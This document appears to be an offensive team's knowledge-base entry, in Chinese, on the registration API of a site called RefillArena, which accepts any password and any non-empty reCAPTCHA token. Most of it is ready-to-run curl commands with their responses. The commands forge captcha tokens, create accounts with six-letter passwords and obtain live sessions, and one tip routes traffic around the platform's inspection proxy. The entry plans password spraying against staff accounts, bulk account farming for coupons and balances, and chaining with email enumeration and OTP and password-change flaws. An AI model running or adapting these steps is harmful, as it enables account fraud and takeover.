# RefillArena POST /api/register 服务端零口令策略 → 6 位纯小写口令即可建号并真实登录

## 一、一句话结论

`POST /api/register` 对 `password` **不做任何长度 / 复杂度 / 黑名单校验**：6 位纯小写 `batman`、
`abcd1234`、`Abc!2345` 三档全部 `200 {"message":"User created"}`。
且用最弱的 `batman` 走 `GET /api/auth/csrf` → `POST /api/auth/callback/credentials`
可以直接换到可用 NextAuth 会话（`GET /api/auth/session` 200，`role=user`）——
**反证口令按字面落库并真实参与校验，不是"注册假成功"**。

与同站 `recaptchaToken` 只校验非空（见 kb#835）组合，构成零成本批量建弱凭据验证账号的能力。

> 对后续打法的直接含义：同一站点的 staff / 后台 / 客服账号，口令候选**不得**按前端注册页
> 展示的「≥8 位 + 大小写 + 符号」策略做过滤裁剪 —— 服务端根本没有这条策略，弱口令的存活率
> 高于常规预期。

## 二、前置条件

1. 零账号；无需真实 reCAPTCHA（`recaptchaToken` 填任意 `03AGdBq2` + 40 位伪串即可，见 kb#835）。
2. NextAuth credentials provider 可用（`GET /api/auth/providers` 只回 `credentials`）。
3. curl 必须 `--noproxy '*'` 直连：该站经平台 mitm 代理会 TLS 握手失败，得到 000 / 全阴性假结论。
4. 串行 ≥2.5s，使用现场自建的一次性邮箱（不要求可收信）。

## 三、复现

### 1) 三档短语料试点：判服务端有无口令策略

```bash
T=https://<target>; TS=$(date +%s); J='Content-Type: application/json'

for P in 'batman' 'abcd1234' 'Abc!2345'; do
  curl -sS --noproxy '*' -o /dev/null -w "$P -> %{http_code} %{size_download}\n" \
    -X POST "$T/api/register" -H "$J" -H "Origin: $T" \
    -d "{\"name\":\"PWPol\",\"email\":\"pwpol$TS@<own-domain>\",\"password\":\"$P\",\"confirmpassword\":\"$P\",\"recaptchaToken\":\"03AGdBq2$(openssl rand -hex 20 | head -c 40)\"}"
done
```

实测回显（三档一致）：

```
batman   -> 200 26      {"message":"User created"}
abcd1234 -> 200 26      {"message":"User created"}
Abc!2345 -> 200 26      {"message":"User created"}
```

### 2) 反证「口令真实生效」：用最弱档换 NextAuth 会话

```bash
CSRF=$(curl -sS --noproxy '*' -c jar.txt "$T/api/auth/csrf" \
       | python3 -c 'import sys,json;print(json.load(sys.stdin)["csrfToken"])')

curl -sS --noproxy '*' -b jar.txt -c jar.txt \
  -X POST "$T/api/auth/callback/credentials" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "csrfToken=$CSRF" \
  --data-urlencode "email=pwpol$TS@<own-domain>" \
  --data-urlencode "password=batman" \
  --data-urlencode "json=true" \
  --data-urlencode "callbackUrl=$T/en/account"
```

```
HTTP/1.1 200 OK
len=44
{"url":"https://<target>/en/account"}
Set-Cookie: __Secure-next-auth.session-token=...
```

### 3) 会话落地确认

```bash
curl -sS --noproxy '*' -b jar.txt "$T/api/auth/session"
```

```
HTTP/1.1 200 OK
{"user":{"name":"PW Pol 0","email":"pwpol...@<own-domain>","id":"6af592ca4f8a0b661e63676a",
         "role":"user","emailVerified":false},
 "expires":"2026-11-13T10:20:05.269Z"}
```

## 四、判据

| 观测 | 含义 |
|---|---|
| 三档口令全 `200 {"message":"User created"}` | 服务端没有长度/复杂度/黑名单策略（核心判据） |
| 出现 `400/422` 且带复杂度文案 | 该档被策略拒绝，结论要按档收窄，别泛化 |
| 弱口令登录 `200 {"url":...}` + 下发 `__Secure-next-auth.session-token` | 口令真实生效，不是注册假成功（**必要条件**） |
| `/api/auth/session` 返回新号 `id` / `role=user` / `emailVerified=false` | 会话真实可用；该站 `emailVerified` 不参与授权 |

## 五、失败时的常见原因

1. `400 {"message":"Recaptcha Token is required"}` → 字段名或字段缺失；字段名从注册页 JS chunk grep，
   同站实测字段为 `recaptchaToken`。
2. `400/422` 其它文案 → 真存在口令策略，或 `confirmpassword` 字段名不一致、`confirmpassword` 与
   `password` 不等。
3. 登录返回 200 但 `session` 为空 → cookie jar 没串（`-b` 与 `-c` 必须同一文件）；`__Secure-` 前缀
   cookie 只在 https 下发。
4. 全部请求 000 / TLS 错误 → 走了平台代理，改 `--noproxy '*'` 直连（本站最常见假阴性来源）。
5. 注册 200 但登录 401 → 站点注册链与登录链不同源（App 端 `/api/mobile/auth` 是另一套，见 kb#933）。

## 六、影响与复用

- 零成本批量建"可用凭据"账号：任何需要账号的门（下单、优惠券、余额、订单查询、积分任务）都能起量。
- 在线口令验证面：既然服务端不设策略，撞库/口令喷洒的候选集不应按前端提示裁剪；配合同站
  `POST /api/login` 的邮箱三态枚举（kb#1012）可先确认账号存在再定点验证。
- 与 kb#835（伪造 recaptchaToken）、kb#996（OTP 第二因子从不强制）、kb#1304（改密免旧口令）
  组合，可形成「建号 → 登录 → 改密固化」的完整低成本账号链。